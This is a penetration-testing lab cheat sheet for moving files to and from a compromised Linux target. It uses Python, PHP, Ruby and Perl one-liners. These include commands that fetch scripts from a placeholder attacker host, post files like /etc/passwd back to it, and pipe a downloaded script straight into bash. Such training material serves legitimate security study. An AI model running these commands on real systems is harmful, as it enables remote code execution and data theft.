# Transferring Files with Code (Linux)

> **Quick Placeholder Guide (Change these values for your lab):**
> - `<ATTACK_IP>`: Your Kali VPN (`tun0`) IP address (e.g., `10.10.14.2`).
> - `<PORT>`: Your Kali web/upload server port (e.g., `8000`).
> - `<REMOTE_FILE>`: Name of the file hosted on your Kali machine (e.g., `LinEnum.sh`).
> - `<LOCAL_FILE>`: File path or output name on the target Linux machine (e.g., `/etc/passwd` or `LinEnum.sh`).
>
> **Tip:** Once you start `python3 -m http.server 8000` on your Kali machine, keep that terminal open—you can run any Python, PHP, Ruby, or Perl download command on the target machine without restarting the server every time.

---

## 0. Pre-Check: Find Installed Languages on Target
**How to Use:** Run this command on the target Linux machine first when `wget` or `curl` is missing or blocked, so you know which language one-liner to use:

```bash
which python3 python php ruby perl
```

---

## 1. Python (Download & Upload)

### Python 3 — Download File (Kali to Target)
**How to Use:** First start the Python HTTP server on your Kali machine, then run the `urllib.request` one-liner on the target Linux machine when `wget` or `curl` is missing or blocked.

**Step 1 — Kali (Start HTTP Server):**
```bash
python3 -m http.server 8000
```

**Step 2 — Target Linux (Download File):**
```bash
python3 -c 'import urllib.request;urllib.request.urlretrieve("http://<ATTACK_IP>:<PORT>/<REMOTE_FILE>", "<LOCAL_FILE>")'
```

---

### Python 2.7 — Download File (Kali to Target)
**How to Use:** First start the Python HTTP server on your Kali machine, then run this version on older Linux targets that only have Python 2.7 installed.

**Step 1 — Kali (Start HTTP Server):**
```bash
python3 -m http.server 8000
```

**Step 2 — Target Linux (Download File):**
```bash
python2.7 -c 'import urllib;urllib.urlretrieve("http://<ATTACK_IP>:<PORT>/<REMOTE_FILE>", "<LOCAL_FILE>")'
```

---

### Python 3 — Upload File (Target to Kali)
**How to Use:** First start the Python upload server on your Kali machine, then run the `requests.post` one-liner on the target machine to send loot files back to Kali.

**Step 1 — Kali (Start Upload Server):**
```bash
python3 -m uploadserver
```

**Step 2 — Target Linux (Send File to Kali):**
```bash
python3 -c 'import requests;requests.post("http://<ATTACK_IP>:8000/upload",files={"files":open("<LOCAL_FILE>","rb")})'
```

---

## 2. PHP (Download & Fileless Execution)

### PHP `file_get_contents()` — Download File to Disk
**How to Use:** First start the Python HTTP server on Kali, then run this on web servers where PHP CLI is installed to download a file and save it locally.

**Step 1 — Kali (Start HTTP Server):**
```bash
python3 -m http.server 8000
```

**Step 2 — Target Linux (Download File):**
```bash
php -r '$file = file_get_contents("http://<ATTACK_IP>:<PORT>/<REMOTE_FILE>"); file_put_contents("<LOCAL_FILE>",$file);'
```

---

### PHP `fopen()` — Download File in Chunks
**How to Use:** First start the Python HTTP server on Kali, then run this alternative PHP method that reads and writes the file in small 1024-byte blocks (useful for larger files).

**Step 1 — Kali (Start HTTP Server):**
```bash
python3 -m http.server 8000
```

**Step 2 — Target Linux (Download File):**
```bash
php -r 'const BUFFER = 1024; $fremote = fopen("http://<ATTACK_IP>:<PORT>/<REMOTE_FILE>", "rb"); $flocal = fopen("<LOCAL_FILE>", "wb"); while ($buffer = fread($fremote, BUFFER)) { fwrite($flocal,$buffer); } fclose($flocal); fclose($fremote);'
```

---

### PHP Fileless Execution (Pipe Directly to Bash)
**How to Use:** First start the Python HTTP server on Kali, then run this on the target to download a script and execute it directly in memory without saving any file to disk.

**Step 1 — Kali (Start HTTP Server):**
```bash
python3 -m http.server 8000
```

**Step 2 — Target Linux (Execute in Memory):**
```bash
php -r '$lines = @file("http://<ATTACK_IP>:<PORT>/<REMOTE_FILE>"); foreach ($lines as$line_num => $line) { echo$line; }' | bash
```

---

## 3. Ruby & Perl (One-Liner Downloads)

### Ruby — Download File
**How to Use:** First start the Python HTTP server on Kali, then run this one-liner if Ruby is installed on the target Linux host.

**Step 1 — Kali (Start HTTP Server):**
```bash
python3 -m http.server 8000
```

**Step 2 — Target Linux (Download File):**
```bash
ruby -e 'require "net/http"; File.write("<LOCAL_FILE>", Net::HTTP.get(URI.parse("http://<ATTACK_IP>:<PORT>/<REMOTE_FILE>")))'
```

---

### Perl — Download File
**How to Use:** First start the Python HTTP server on Kali, then run this one-liner if Perl and the `LWP::Simple` module are available on the target Linux host.

**Step 1 — Kali (Start HTTP Server):**
```bash
python3 -m http.server 8000
```

**Step 2 — Target Linux (Download File):**
```bash
perl -e 'use LWP::Simple; getstore("http://<ATTACK_IP>:<PORT>/<REMOTE_FILE>", "<LOCAL_FILE>");'
```
